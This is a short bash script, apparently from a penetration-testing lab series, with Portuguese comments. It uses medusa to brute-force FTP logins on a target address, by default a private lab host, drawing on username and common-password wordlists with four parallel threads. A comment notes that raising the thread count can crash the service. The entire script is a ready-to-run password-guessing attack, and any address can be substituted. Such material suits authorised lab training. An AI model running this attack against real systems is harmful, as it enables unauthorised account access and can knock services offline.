#!/usr/bin/env bash
# forca bruta no ftp do alvo de laboratorio
# uso: ./02-bruteforce-ftp.sh 192.168.56.101

set -euo pipefail

ALVO="${1:-192.168.56.101}"
USERS="../wordlists/usuarios.txt"
PASS="../wordlists/senhas-comuns.txt"

# -t 4 roda 4 testes em paralelo
# subir demais as threads pode derrubar o servico
medusa -h "$ALVO" -U "$USERS" -P "$PASS" -M ftp -t 4
